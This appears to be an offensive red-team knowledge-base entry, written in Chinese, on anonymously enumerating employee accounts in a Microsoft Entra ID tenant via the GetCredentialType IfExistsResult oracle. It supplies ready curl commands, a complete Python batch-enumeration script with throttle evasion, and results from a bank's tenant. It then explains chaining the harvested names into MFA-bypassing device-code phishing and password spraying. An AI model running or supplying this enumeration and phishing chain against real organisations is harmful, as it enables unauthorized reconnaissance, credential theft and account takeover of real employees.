# Entra 员工账号匿名枚举（GetCredentialType / IfExistsResult oracle）

## 0. 适用面与前置

- 目标用 Entra ID（Azure AD）做员工 SSO：入口形如 `https://mfa.<TARGET>/`、`https://<TARGET>/login`，
  一跳转就是 `https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/authorize?client_id=...`。
- 邮件域已在租户中验证（userrealm 返回 Managed 或 Federated 均可枚举）。
- 无需账号、Cookie、验证码、client_id；只要出网到 `login.microsoftonline.com`。
- 本机若设了系统代理，**必须** `curl --noproxy '*'` / Python 用空 ProxyHandler，
  否则会拿到代理错误页并当成 200 解析（最常见的假阳性来源）。

## 1. 取租户 ID 与命名规则（决定命中率的一步）

```bash
# a) 从 SSO/mfa 入口的 302 Location 直接拿租户 GUID
curl -s --noproxy '*' -o /dev/null -D - 'https://mfa.<TARGET>/' | grep -i '^location:'
#    Location: https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/authorize?client_id=...

# b) 确认域已托管 + 拿品牌名
curl -s --noproxy '*' \
  "https://login.microsoftonline.com/common/userrealm/<any>@<DOMAIN>?api-version=2.1"
#    200 {"NameSpaceType":"Managed","FederationBrandName":"...","DomainName":"<DOMAIN>"}

# c) 租户品牌块里的 UserIdLabel = 员工登录名格式（如 nombre.apellido@<DOMAIN>）
#    打开 authorize 页 HTML / 相关品牌配置，找 UserIdLabel、FederationBrandName、
#    AccessRecoveryLink（后者常暴露口令找回子域，是下一个入口）。
```

`UserIdLabel` 是本条最值钱的泄露：把盲猜从「几百个候选命中 0~1 个」变成「30 个候选命中 3 个」。

## 2. 单发定性（30 秒，先证明真假分叉再批跑）

```bash
curl -s --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -X POST 'https://login.microsoftonline.com/common/GetCredentialType?mkt=es-AR' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<known-real>@<DOMAIN>","isOtherIdpSupported":true,"checkPhones":false,
       "isRemoteNGCSupported":true,"isCookieBannerShown":false,"isFidoSupported":true,
       "originalRequest":"","country":"AR","forceotclogin":false,"otcloginflow":"",
       "isAccessPassSupported":true}'
```

判据：

| 字段 | 含义 |
|---|---|
| `IfExistsResult: 0` | **账号存在**（并返回 `Credentials.PrefCredential` / `HasPassword`） |
| `IfExistsResult: 1` | 账号不存在 |
| 其它值 / `ThrottleStatus != 0` / HTTP 429 | 被节流，降速重测后再判，不要直接下结论 |

必做三件对照，否则结论不成立：
1. 已知真实员工（或至少一个确定存在的内部地址）→ 0；
2. 随机串 `zz9q7x2vnonexistent@<DOMAIN>` → 1；
3. 对外客服邮箱（如 `info@`、`soporte@`）→ 通常 1，证明它只认租户内的真实用户。

同一 body 换租户端点 `https://login.microsoftonline.com/<TENANT_ID>/GetCredentialType?mkt=es-AR`
复测一次，两边结论应一致（`common` 与租户级都可枚举）。

## 3. 批量脚本

```python
#!/usr/bin/env python3
# entra_gct_enum.py  —  Entra GetCredentialType 员工邮箱存在性枚举
# 用法: TENANT=<guid> DOMAIN=<domain> MKT=es-AR COUNTRY=AR DELAY=2.5 \
#       python3 entra_gct_enum.py candidates.txt > gct_results.tsv
import json, os, sys, time, urllib.request

TENANT  = os.environ.get("TENANT", "")          # 空则用 common
DOMAIN  = os.environ.get("DOMAIN", "")
MKT     = os.environ.get("MKT", "es-AR")
COUNTRY = os.environ.get("COUNTRY", "AR")
DELAY   = float(os.environ.get("DELAY", "2.5"))

URL = "https://login.microsoftonline.com/%s/GetCredentialType?mkt=%s" % (TENANT or "common", MKT)

def payload(user):
    return json.dumps({
        "username": user, "isOtherIdpSupported": True, "checkPhones": False,
        "isRemoteNGCSupported": True, "isCookieBannerShown": False,
        "isFidoSupported": True, "originalRequest": "",
        "country": COUNTRY, "forceotclogin": False, "otcloginflow": "",
        "isAccessPassSupported": True,
    }).encode()

# 强制直连：忽略系统代理（关键，否则代理页造成假 200）
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def probe(user):
    req = urllib.request.Request(URL, data=payload(user),
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "Mozilla/5.0"})
    try:
        with OPENER.open(req, timeout=20) as r:
            j = json.loads(r.read().decode("utf-8", "replace"))
    except Exception as e:
        return None, None, "ERR:%s" % e
    return j.get("IfExistsResult"), j.get("ThrottleStatus"), ""

print("username\tIfExistsResult\tThrottleStatus\terror")
for line in open(sys.argv[1], encoding="utf-8"):
    u = line.strip().lower()
    if not u:
        continue
    if "@" not in u:
        u = "%s@%s" % (u, DOMAIN)
    ie, th, err = probe(u)
    print("%s\t%s\t%s\t%s" % (u, ie, th, err), flush=True)
    if err or (th not in (None, 0)):
        time.sleep(DELAY * 4)          # 疑似节流：大幅降速
    time.sleep(DELAY)
```

候选表生成建议（按优先级）：
1. 从 `UserIdLabel` 直接套模板：`nombre.apellido`、`n.apellido`、`nombreapellido`；
2. 已知员工姓名（LinkedIn / 官网团队页 / 大会讲者 / GitHub commit author）→ 换模板；
3. 职能地址（soporte / rrhh / seguridad / it / admin）作为对照，多数为 1；
4. 每批末尾追加 `zz9q7x2vnonexistent@<DOMAIN>` 随机串做阴性对照。

## 4. 实测数据形态（某银行员工租户）

- 49 次请求（30 个人名模板 + 19 个职能地址，间隔 2~3s）：命中 3 条（均为两段式 `nombre.apellido`），
  其余 46 条 = 1；`ThrottleStatus` **全程 0**、无 429。
- 三名命中账号复测 2/2 稳定 0；随机串与一个不存在人名复测 2/2 稳定 1。
- 结论：该 oracle 无速率门槛、不涉及口令、不会锁定账号，可无限量生产真实员工名单。

## 5. 与后续攻击面的串联

枚举出的名单本身价值有限，真正的前置价值在于把它接到同租户的下一个面：

1. **device-code 钓鱼**：若同租户客户端误开 `Allow public client flows`，
   `POST /<TENANT_ID>/oauth2/v2.0/devicecode` 可匿名签发 `device_code`，
   再轮询 `authorization_pending`。把 `verification_uri` 定向投给枚举出的真实员工，
   对方一旦在真实 Entra 页面完成 MFA，攻击者即可拿到 access/refresh token（绕过 MFA）。
   （本环境同租户已单独验证该面，见 KB 条目 `entra-confidential-app-public-client-flows-devicecode-phishi`。）
2. **口令找回 / 注册面**：`AccessRecoveryLink` 指向的自建口令管理站常是独立入口。
3. **口令喷射**：仅在确认 ROPC 开启时逐账号低频验（见 KB `entra-id-public-client-ropc-password-grant-account-enum-orac`），
   注意智能锁定阈值，本文的 GetCredentialType 枚举本身**不会**触发锁定。

## 6. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部返回 1（含真实员工） | 命名规则错（用了 `nombre.apellido` 但企业是 `n.apellido` / 别名）；回第 1 步重看 `UserIdLabel` |
| 全部返回相同值 | 走了系统代理，拿到代理页；`--noproxy '*'` / 空 ProxyHandler 后重测 |
| `IfExistsResult` 非 0/1 或 429 | 节流；把间隔提到 5~10s，或换 `common` ↔ 租户端点 |
| `AADSTS90002` / `NameSpaceType=Unknown` | 该域不在这个租户，或域未验证；换域 |
| 对外邮箱也返回 0 | 该地址确实是租户内账号（如共享邮箱），不是误判 |
| B2C / CIAM 租户 | 响应结构与值域不同，`IfExistsResult` 可能不存在，本条不适用 |
| 域名是 Federated | 仍可枚举；`userrealm` 里会带 `AuthURL`（本地 AD FS），后续口令面要打那边 |